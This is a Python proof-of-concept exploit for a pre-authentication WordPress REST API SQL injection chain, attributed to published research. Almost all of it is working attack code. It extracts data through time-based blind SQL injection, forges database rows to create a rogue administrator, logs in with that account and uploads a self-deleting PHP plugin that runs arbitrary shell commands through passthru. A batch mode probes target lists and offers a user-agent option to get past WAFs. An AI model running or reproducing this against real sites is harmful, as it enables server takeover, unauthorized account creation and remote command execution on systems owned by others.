#!/usr/bin/env python3
"""wp2shell PoC.

Pre-auth timing-based SQL injection PoC for the WordPress REST API batch-route
confusion chain (CVE-2026-63030 + CVE-2026-60137). Research + disclosure:

  https://slcyber.io/research-center/wp2shell-pre-authentication-rce-in-wordpress-core
  https://www.aikido.dev/blog/unauthenticated-rce-in-wordpress-wp2shell
  https://wordpress.org/news/2026/07/wordpress-7-0-2-release/

Affected WordPress 6.9.0-6.9.4 and 7.0.0-7.0.1. Fixed in 6.9.5 and 7.0.2.

Single target:
    poc.py TARGET_URL
    poc.py TARGET_URL 'SELECT DATABASE()'
    poc.py TARGET_URL -c COMMAND

Batch detection (no exploitation) over a targets file:
    poc.py -l TARGETS_FILE [--out FILE.json] [--user-agent UA]
"""
import argparse
import base64
import hashlib
import html
import io
import json
import os
import re
import secrets
import statistics
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid
import zipfile
from datetime import datetime, timezone
from http.cookiejar import CookieJar
from pathlib import Path


class Wp2ShellError(RuntimeError):
    """Recoverable wp2shell failure (calibration/escalation step) -- callers
    may catch and decide how to surface it rather than aborting the process."""


class Wp2ShellSession:
    """One wp2shell target session: jitter calibration + scalar/int reads + escalation."""

    def __init__(self, base_url, timeout=30, user_agent=None):
        self.base_url = base_url.rstrip("/")
        self.batch_url = f"{self.base_url}/?rest_route=/batch/v1"
        self.timeout = timeout
        self.user_agent = user_agent
        self.sleep_delay = 0.4
        self.fast = None
        self.slow = None
        self.threshold = None
        self.retry_band = None

    def send_batch(self, requests, timeout=None):
        if timeout is None:
            timeout = self.timeout
        headers = {"Content-Type": "application/json"}
        if self.user_agent:
            headers["User-Agent"] = self.user_agent
        request = urllib.request.Request(
            self.batch_url,
            data=json.dumps(
                {
                    "requests": [
                        {"method": "POST", "path": "http://:"},
                        {
                            "method": "POST",
                            "path": "/wp/v2/posts",
                            "body": {"requests": requests},
                        },
                        {"method": "POST", "path": "/batch/v1"},
                    ]
                }
            ).encode(),
            headers=headers,
            method="POST",
        )
        with urllib.request.urlopen(request, timeout=timeout) as response:
            return response.read()

    def probetime(self, condition):
        started = time.perf_counter()
        self.send_batch(
            [
                {"method": "GET", "path": "http://:"},
                {
                    "method": "GET",
                    "path": "/wp/v2/categories?"
                    + urllib.parse.urlencode(
                        {
                            "author_exclude": f"SELECT IF(({condition}),SLEEP({self.sleep_delay}),0)"
                        }
                    ),
                },
                {"method": "GET", "path": "/wp/v2/posts"},
            ],
            self.timeout,
        )
        return time.perf_counter() - started

    def calibrate(self):
        #desync the batch handlers and push the delay above current jitter
        fast = 0.0
        slow = 0.0
        jitter = 0.0
        for _ in range(3):
            fast_samples = [self.probetime("1=0") for _ in range(5)]
            slow_samples = [self.probetime("1=1") for _ in range(3)]
            fast = statistics.median(fast_samples)
            slow = statistics.median(slow_samples)
            jitter = statistics.median(abs(sample - fast) for sample in fast_samples)
            if slow - fast > max(0.06, jitter * 8):
                self.fast = fast
                self.slow = slow
                self.threshold = (fast + slow) / 2
                self.retry_band = max(0.02, jitter * 3)
                return True
            self.sleep_delay *= 2
        # keep last-iteration metrics for diagnostics even on negative result
        self.fast = fast
        self.slow = slow
        self.threshold = (fast + slow) / 2
        self.retry_band = max(0.02, jitter * 3)
        return False

    def iscondtrue(self, condition):
        elapsed = self.probetime(condition)
        if abs(elapsed - self.threshold) > self.retry_band:
            return elapsed > self.threshold
        return statistics.median(
            [elapsed, self.probetime(condition), self.probetime(condition)]
        ) > self.threshold

    def getscalar(self, query, max_length):
        expression = f"COALESCE(({query}),'')"
        lower, upper = 0, max_length

        while lower < upper:
            middle = (lower + upper + 1) // 2
            if self.iscondtrue(f"CHAR_LENGTH({expression}) >= {middle}"):
                lower = middle
            else:
                upper = middle - 1

        result = ""
        for position in range(1, lower + 1):
            lower_byte, upper_byte = 32, 126
            while lower_byte < upper_byte:
                middle = (lower_byte + upper_byte + 1) // 2
                if self.iscondtrue(
                    f"ASCII(SUBSTRING({expression},{position},1)) >= {middle}"
                ):
                    lower_byte = middle
                else:
                    upper_byte = middle - 1
            result += chr(lower_byte)

        return result

    def getint(self, query):
        expression = f"COALESCE(({query}),0)"
        lower, upper = 0, 1

        while self.iscondtrue(f"{expression} >= {upper}"):
            lower, upper = upper, upper * 2

        while lower < upper:
            middle = (lower + upper + 1) // 2
            if self.iscondtrue(f"{expression} >= {middle}"):
                lower = middle
            else:
                upper = middle - 1

        return lower

    @staticmethod
    def sql_hex(value):
        return f"0x{value.encode().hex()}" if value else "''"

    @staticmethod
    def post_row(post_id, content, title, status, name, parent, post_type):
        hex_ = Wp2ShellSession.sql_hex
        return ",".join(
            (
                str(post_id),
                "1",
                hex_("2020-01-01 00:00:00"),
                hex_("2020-01-01 00:00:00"),
                hex_(content),
                hex_(title),
                "''",
                hex_(status),
                hex_("closed"),
                hex_("closed"),
                "''",
                hex_(name),
                "''",
                "''",
                hex_("2020-01-01 00:00:00"),
                hex_("2020-01-01 00:00:00"),
                "''",
                str(parent),
                "''",
                "0",
                hex_(post_type),
                "''",
                "0",
            )
        )

    def escalate(self, command):
        probe_request = urllib.request.Request(
            f"{self.base_url}/?rest_route=/wp/v2/posts&per_page=1&_fields=link",
        )
        if self.user_agent:
            probe_request.add_header("User-Agent", self.user_agent)
        with urllib.request.urlopen(probe_request, timeout=15) as response:
            published_items = json.loads(response.read())

        if not published_items or not published_items[0].get("link"):
            raise Wp2ShellError("[-] oembed fail")

        #seed 3 oembed posts, so the forged cache objects have database backing.
        token = secrets.token_hex(6)
        public_post = urllib.parse.urlsplit(published_items[0]["link"])
        embed_urls = [
            urllib.parse.urlunsplit(
                (
                    public_post.scheme,
                    public_post.netloc,
                    public_post.path,
                    public_post.query,
                    f"{token}{index}",
                )
            )
            for index in range(3)
        ]

        seed_content = "".join(
            f'[embed width="500" height="750"]{embed_url}[/embed]'
            for embed_url in embed_urls
        )
        seed_query = (
            "1) AND 1=0 UNION ALL SELECT "
            + self.post_row(0, seed_content, "seed", "publish", "seed", 0, "post")
            + " -- -"
        )
        self.send_batch(
            [
                {"method": "GET", "path": "http://:"},
                {
                    "method": "GET",
                    "path": "/wp/v2/widgets?"
                    + urllib.parse.urlencode(
                        {
                            "author_exclude": seed_query,
                            "per_page": -1,
                            "orderby": "none",
                            "context": "view",
                        }
                    ),
                },
                {"method": "GET", "path": "/wp/v2/posts"},
            ],
            60,
        )

        #recover seeded row IDs through blind SQLi
        posts_table = self.getscalar(
            "SELECT TABLE_NAME "
            "FROM INFORMATION_SCHEMA.TABLES "
            "WHERE TABLE_SCHEMA=DATABASE() "
            "AND RIGHT(TABLE_NAME,6)=0x5f706f737473 "
            "ORDER BY CHAR_LENGTH(TABLE_NAME),TABLE_NAME LIMIT 1",
            64,
        )
        if not re.fullmatch(r"[A-Za-z0-9_$]+", posts_table):
            raise Wp2ShellError("[-] SQL failed")

        table_prefix = posts_table[:-5]
        admin_id = self.getint(
            f"SELECT u.ID FROM `{table_prefix}users` u "
            f"JOIN `{table_prefix}usermeta` m ON m.user_id=u.ID "
            f"WHERE m.meta_key={self.sql_hex(table_prefix + 'capabilities')} "
            "AND INSTR(m.meta_value,"
            + self.sql_hex('s:13:"administrator";b:1;')
            + ")>0 "
            "ORDER BY u.ID LIMIT 1"
        )
        if admin_id < 1:
            raise Wp2ShellError("[-] admin failed")

        embedsize = 'a:2:{s:5:"width";s:3:"500";s:6:"height";s:3:"750";}'
        cache_post_ids = []

        for embed_url in embed_urls:
            cache_key = hashlib.md5((embed_url + embedsize).encode()).hexdigest()
            cache_post_id = self.getint(
                f"SELECT ID FROM `{posts_table}` "
                "WHERE post_type=0x6f656d6265645f6361636865 "
                f"AND post_name=0x{cache_key.encode().hex()} "
                "ORDER BY ID DESC LIMIT 1",
            )
            if cache_post_id < 1:
                raise Wp2ShellError("[-] oEmbed failed")
            cache_post_ids.append(cache_post_id)

        if len(set(cache_post_ids)) != 3:
            raise Wp2ShellError("[-] oEmbed failed")

        username = f"w2s_{token}"
        password = f"W2s!{secrets.token_urlsafe(15)}"
        email = f"{username}@wp2shell.shellcode.lol"
        outer_loop_id = 1800000000 + secrets.randbelow(100000000)
        nav_item_id = outer_loop_id + 1
        inner_loop_id = outer_loop_id + 2

        changeset = json.dumps(
            {
                f"nav_menu_item[{nav_item_id}]": {
                    "value": {
                        "object_id": 0,
                        "object": "",
                        "menu_item_parent": 0,
                        "position": 0,
                        "type": "custom",
                        "title": "proof",
                        "url": "https://github.com/sergiointel/wp2shell-poc",
                        "target": "",
                        "attr_title": "",
                        "description": "proof",
                        "classes": "",
                        "xfn": "",
                        "status": "publish",
                        "nav_menu_term_id": 0,
                        "_invalid": False,
                    },
                    "type": "nav_menu_item",
                    "user_id": admin_id,
                }
            },
            separators=(",", ":"),
        )

        #recast the seeded rows into a changeset, oEmbed trigger, and parse_request hook
        poisoned_posts = (
            self.post_row(0, f'[embed width="500" height="750"]{embed_urls[1]}[/embed]', "trigger", "publish", "trigger", 0, "post"),
            self.post_row(cache_post_ids[0], changeset, "changeset", "future", str(uuid.uuid4()), outer_loop_id, "customize_changeset"),
            self.post_row(outer_loop_id, "outer", "outer", "draft", "outer", cache_post_ids[0], "post"),
            self.post_row(cache_post_ids[1], "", "cache", "publish", "cache", cache_post_ids[0], "post"),
            self.post_row(nav_item_id, "nav", "nav", "publish", "nav", cache_post_ids[2], "nav_menu_item"),
            self.post_row(cache_post_ids[2], "parse", "parse", "parse", "parse", inner_loop_id, "request"),
            self.post_row(inner_loop_id, "inner", "inner", "draft", "inner", cache_post_ids[2], "post"),
        )
        escalation_query = (
            "1) AND 1=0 UNION ALL SELECT "
            + " UNION ALL SELECT ".join(poisoned_posts)
            + " -- -"
        )
        new_admin = {
            "username": username,
            "email": email,
            "password": password,
            "roles": ["administrator"],
        }

        #publish as the extracted admin, then re-enter the same batch, and run user creation
        self.send_batch(
            [
                {"method": "GET", "path": "http://:"},
                {
                    "method": "GET",
                    "path": "/wp/v2/widgets?"
                    + urllib.parse.urlencode(
                        {
                            "author_exclude": escalation_query,
                            "per_page": -1,
                            "orderby": "none",
                            "context": "view",
                        }
                    ),
                },
                {"method": "GET", "path": "/wp/v2/posts"},
                {"method": "POST", "path": "/wp/v2/users", "body": new_admin},
                {"method": "POST", "path": "/wp/v2/users", "body": new_admin},
            ],
            60,
        )

        session = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(CookieJar())
        )
        if self.user_agent:
            session.addheaders = [("User-Agent", self.user_agent)]
        session.open(f"{self.base_url}/wp-login.php", timeout=15).read()
        login_request = urllib.request.Request(
            f"{self.base_url}/wp-login.php",
            data=urllib.parse.urlencode(
                {
                    "log": username,
                    "pwd": password,
                    "wp-submit": "Log In",
                    "redirect_to": f"{self.base_url}/wp-admin/",
                    "testcookie": "1",
                }
            ).encode(),
            method="POST",
        )

        session.open(login_request, timeout=30).read()
        with session.open(f"{self.base_url}/wp-admin/users.php", timeout=30) as response:
            users_page = response.read().decode(errors="replace")

        if username not in users_page:
            raise Wp2ShellError("[-] admin failed")

        #return command output, and deactivate and unlink
        plugin_slug = f"sgio-wp2shell-{token}"
        command_route = secrets.token_hex(12)
        command_marker = secrets.token_hex(12)
        plugin_source = f"""<?php
/* Plugin Name: {plugin_slug} */
add_action('rest_api_init', function () {{
    register_rest_route('wp2shell/v1', '/{command_route}', array(
        'methods' => 'POST',
        'permission_callback' => '__return_true',
        'callback' => function ($request) {{
            ob_start();
            passthru(base64_decode($request->get_param('c')) . ' 2>&1');
            $output = ob_get_clean();
            require_once ABSPATH . 'wp-admin/includes/plugin.php';
            deactivate_plugins(plugin_basename(__FILE__), true);
            @unlink(__FILE__);
            return new WP_REST_Response(array(
                'marker' => '{command_marker}',
                'output' => $output,
            ));
        }},
    ));
}});
""".encode()

        plugin_zip = io.BytesIO()
        with zipfile.ZipFile(plugin_zip, "w", zipfile.ZIP_DEFLATED) as archive:
            archive.writestr(f"{plugin_slug}/{plugin_slug}.php", plugin_source)

        with session.open(
            f"{self.base_url}/wp-admin/plugin-install.php?tab=upload", timeout=30
        ) as response:
            upload_page = response.read().decode(errors="replace")

        nonce = re.search(r'name="_wpnonce" value="([^"]+)"', upload_page)
        if not nonce:
            raise Wp2ShellError("[-] plugin failed")

        boundary = f"----wp2shell{secrets.token_hex(12)}"
        multipart = b"".join(
            (
                (
                    f"--{boundary}\r\n"
                    'Content-Disposition: form-data; name="_wpnonce"\r\n\r\n'
                    f"{nonce.group(1)}\r\n"
                ).encode(),
                (
                    f"--{boundary}\r\n"
                    'Content-Disposition: form-data; name="_wp_http_referer"\r\n\r\n'
                    "/wp-admin/plugin-install.php?tab=upload\r\n"
                ).encode(),
                (
                    f"--{boundary}\r\n"
                    f'Content-Disposition: form-data; name="pluginzip"; filename="{plugin_slug}.zip"\r\n'
                    "Content-Type: application/zip\r\n\r\n"
                ).encode(),
                plugin_zip.getvalue(),
                f"\r\n--{boundary}--\r\n".encode(),
            )
        )
        upload_request = urllib.request.Request(
            f"{self.base_url}/wp-admin/update.php?action=upload-plugin",
            data=multipart,
            headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
            method="POST",
        )

        with session.open(upload_request, timeout=60) as response:
            install_page = response.read().decode(errors="replace")

        activation_link = re.search(
            r'href="([^"]*plugins\.php\?action=activate[^"]*)"', install_page
        )
        if not activation_link:
            raise Wp2ShellError("[-] plugin failed")

        session.open(
            urllib.parse.urljoin(
                f"{self.base_url}/wp-admin/", html.unescape(activation_link.group(1))
            ),
            timeout=30,
        ).read()

        command_headers = {"Content-Type": "application/json"}
        if self.user_agent:
            command_headers["User-Agent"] = self.user_agent
        command_request = urllib.request.Request(
            f"{self.base_url}/?rest_route=/wp2shell/v1/{command_route}",
            data=json.dumps(
                {"c": base64.b64encode(command.encode()).decode()}
            ).encode(),
            headers=command_headers,
            method="POST",
        )
        with urllib.request.urlopen(command_request, timeout=60) as response:
            command_result = json.loads(response.read())

        if command_result.get("marker") != command_marker:
            raise Wp2ShellError("[-] command failed")

        print(f"[+] administrator: {username}:{password}")
        print(command_result["output"], end="")


def parse_target_lines(path):
    """Read (section_label, url) pairs from a targets file.

    Blank lines and lines starting with '#' are ignored. A full-line '#'
    comment updates the section label used to group the URL that follows,
    so the file layout `# program name (platform)` / `https://target` works.
    Lines that are not http(s) URLs are skipped with a stderr warning so a
    malformed targets file is surfaced before any HTTP traffic is sent.
    """
    section = ""
    targets = []
    with open(path, "r", encoding="utf-8") as handle:
        for raw in handle:
            line = raw.strip()
            if not line:
                continue
            if line.startswith("#"):
                section = line.lstrip("#").strip() or section
                continue
            scheme = urllib.parse.urlsplit(line).scheme.lower()
            if scheme not in ("http", "https"):
                print(
                    f"[-] skipping non-URL line in {path}: {line!r}",
                    file=sys.stderr,
                )
                continue
            targets.append((section, line))
    return targets


def run_batch(targets_path, per_target_timeout, out_file, user_agent):
    targets = parse_target_lines(targets_path)
    if not targets:
        print(f"[-] no targets found in {targets_path}", file=sys.stderr)
        return 2

    print(f"[*] scanning {len(targets)} target(s) from {targets_path}")
    print(
        "[*] detection mode: active SQL timing probing (no RCE) -- "
        "exploitation requires per-target authorization"
    )

    results = []
    vulnerable_count = 0
    error_count = 0
    interrupted = False
    start_at = time.perf_counter()

    for index, (section, url) in enumerate(targets, 1):
        print(f"\n[{index}/{len(targets)}] {url}  ({section})")
        entry = {
            "url": url,
            "section": section,
            "status": "unknown",
            "fast_seconds": None,
            "slow_seconds": None,
            "sleep_delay_seconds": None,
            "error": None,
        }
        try:
            session = Wp2ShellSession(
                url, timeout=per_target_timeout, user_agent=user_agent
            )
            if session.calibrate():
                entry["status"] = "vulnerable"
                entry["fast_seconds"] = round(session.fast, 3)
                entry["slow_seconds"] = round(session.slow, 3)
                entry["sleep_delay_seconds"] = session.sleep_delay
                vulnerable_count += 1
                print(
                    f"    [+] VULNERABLE  fast={session.fast:.3f}s slow={session.slow:.3f}s sleep={session.sleep_delay}s"
                )
            else:
                entry["status"] = "not_vulnerable"
                entry["fast_seconds"] = (
                    round(session.fast, 3) if session.fast is not None else None
                )
                entry["slow_seconds"] = (
                    round(session.slow, 3) if session.slow is not None else None
                )
                entry["sleep_delay_seconds"] = session.sleep_delay
                fast_repr = (
                    f"{session.fast:.3f}s" if session.fast is not None else "n/a"
                )
                slow_repr = (
                    f"{session.slow:.3f}s" if session.slow is not None else "n/a"
                )
                print(f"    [-] not vulnerable  fast={fast_repr} slow={slow_repr}")
        except KeyboardInterrupt:
            interrupted = True
            entry["status"] = "interrupted"
            entry["error"] = "KeyboardInterrupt"
            print("    [!] interrupted by user -- saving partial results")
            results.append(entry)
            break
        except Exception as exc:
            entry["status"] = "error"
            entry["error"] = f"{type(exc).__name__}: {exc}"
            error_count += 1
            print(f"    [!] error -- {entry['error']}")
        results.append(entry)

    elapsed = time.perf_counter() - start_at
    not_vuln = len(results) - vulnerable_count - error_count
    print("\n" + "=" * 64)
    print("Summary")
    print("=" * 64)
    print(
        f"total: {len(results)}/{len(targets)}  vulnerable: {vulnerable_count}  "
        f"not_vulnerable: {not_vuln}  errors: {error_count}  "
        f"elapsed: {elapsed:.1f}s"
        + ("  [INTERRUPTED]" if interrupted else "")
    )
    if vulnerable_count:
        print("\nvulnerable targets:")
        for entry in [r for r in results if r["status"] == "vulnerable"]:
            print(
                f"  {entry['url']}  ({entry['fast_seconds']}/{entry['slow_seconds']}s)"
                f"  [{entry['section']}]"
            )
    if error_count:
        print("\nerrors:")
        for entry in [r for r in results if r["status"] == "error"]:
            print(f"  {entry['url']}  -- {entry['error']}")

    payload = {
        "scanner": "wp2shell-poc",
        "targets_file": str(Path(targets_path).resolve()),
        "scanned_at": datetime.now(timezone.utc).isoformat(),
        "elapsed_seconds": round(elapsed, 3),
        "total": len(results),
        "planned_total": len(targets),
        "vulnerable": vulnerable_count,
        "not_vulnerable": not_vuln,
        "errors": error_count,
        "interrupted": interrupted,
        "results": results,
    }
    if out_file:
        out_path = Path(out_file)
        out_path.parent.mkdir(parents=True, exist_ok=True)
        tmp_path = out_path.with_suffix(out_path.suffix + ".tmp")
        tmp_path.write_text(json.dumps(payload, indent=2), encoding="utf-8")
        os.replace(tmp_path, out_path)
        print(f"\n[*] results saved to {out_path}")

    if interrupted and vulnerable_count == 0:
        return 1
    if error_count == len(results):
        return 2
    if vulnerable_count == 0:
        return 1
    return 0


def build_parser():
    parser = argparse.ArgumentParser(
        prog="poc.py",
        description=(
            "wp2shell PoC -- detect or exploit CVE-2026-63030 + CVE-2026-60137 "
            "(WordPress REST API batch-route SQLi chain)"
        ),
        usage=(
            "poc.py TARGET_URL [\"SELECT ...\" | -c COMMAND]\n"
            "       poc.py -l TARGETS_FILE [--out FILE] [--user-agent UA]"
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Modes:\n"
            "  TARGET_URL                       detect-only (default)\n"
            "  TARGET_URL 'SELECT ...'          binary-blind scalar SQL read\n"
            "  TARGET_URL -c COMMAND            escalate to RCE and run COMMAND\n"
            "  -l TARGETS_FILE                  batch detect every URL in FILE\n\n"
            "Use only against systems you own or are explicitly authorized to test.\n"
            "Batch mode (-l) never escalates -- per-target escalation needs -c."
        ),
    )
    parser.add_argument(
        "target_url", nargs="?", help="single target base URL (e.g. https://example.com)"
    )
    parser.add_argument(
        "operand",
        nargs="?",
        help='binary-blind SQL scalar -- e.g. "SELECT DATABASE()"',
    )
    parser.add_argument(
        "-c",
        dest="command",
        metavar="COMMAND",
        help="escalate to RCE on the target, then run COMMAND",
    )
    parser.add_argument(
        "-l",
        "--targets-file",
        dest="targets_file",
        metavar="FILE",
        help="batch-scan every URL listed in FILE (detection only)",
    )
    parser.add_argument(
        "--out",
        dest="out_file",
        metavar="FILE",
        help="write batch JSON results to FILE",
    )
    parser.add_argument(
        "--user-agent",
        dest="user_agent",
        metavar="UA",
        help="override the default urllib User-Agent (helps past WAFs)",
    )
    parser.add_argument(
        "--timeout",
        type=int,
        default=30,
        help="per-request HTTP timeout in seconds (default 30)",
    )
    return parser


def main(argv):
    parser = build_parser()
    args = parser.parse_args(argv)

    if args.targets_file:
        if args.target_url or args.operand or args.command:
            parser.error(
                "-l/--targets-file cannot be combined with single-target args"
            )
        return run_batch(
            args.targets_file,
            args.timeout,
            args.out_file,
            args.user_agent,
        )

    if args.command is not None:
        if not args.target_url:
            parser.error("-c COMMAND requires a TARGET_URL")
        if args.operand:
            parser.error("-c TARGET_URL COMMAND -- operand SQL is mutually exclusive")
        session = Wp2ShellSession(
            args.target_url, timeout=args.timeout, user_agent=args.user_agent
        )
        if not session.calibrate():
            print("[-] not vulnerable", file=sys.stderr)
            return 1
        print(f"[+] vulnerable: {session.fast:.3f}s/{session.slow:.3f}s")
        try:
            session.escalate(args.command)
        except Wp2ShellError as exc:
            print(f"[-] escalation failed: {exc}", file=sys.stderr)
            return 1
        return 0

    if args.operand is not None:
        if not args.target_url:
            parser.error("operand 'SELECT ...' requires a TARGET_URL")
        session = Wp2ShellSession(
            args.target_url, timeout=args.timeout, user_agent=args.user_agent
        )
        if not session.calibrate():
            print("[-] not vulnerable", file=sys.stderr)
            return 1
        print(f"[+] vulnerable: {session.fast:.3f}s/{session.slow:.3f}s")
        print(session.getscalar(args.operand, 64))
        return 0

    if args.target_url:
        session = Wp2ShellSession(
            args.target_url, timeout=args.timeout, user_agent=args.user_agent
        )
        if session.calibrate():
            print(f"[+] vulnerable: {session.fast:.3f}s/{session.slow:.3f}s")
            return 0
        print("[-] not vulnerable", file=sys.stderr)
        return 1

    parser.print_help()
    return 2


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
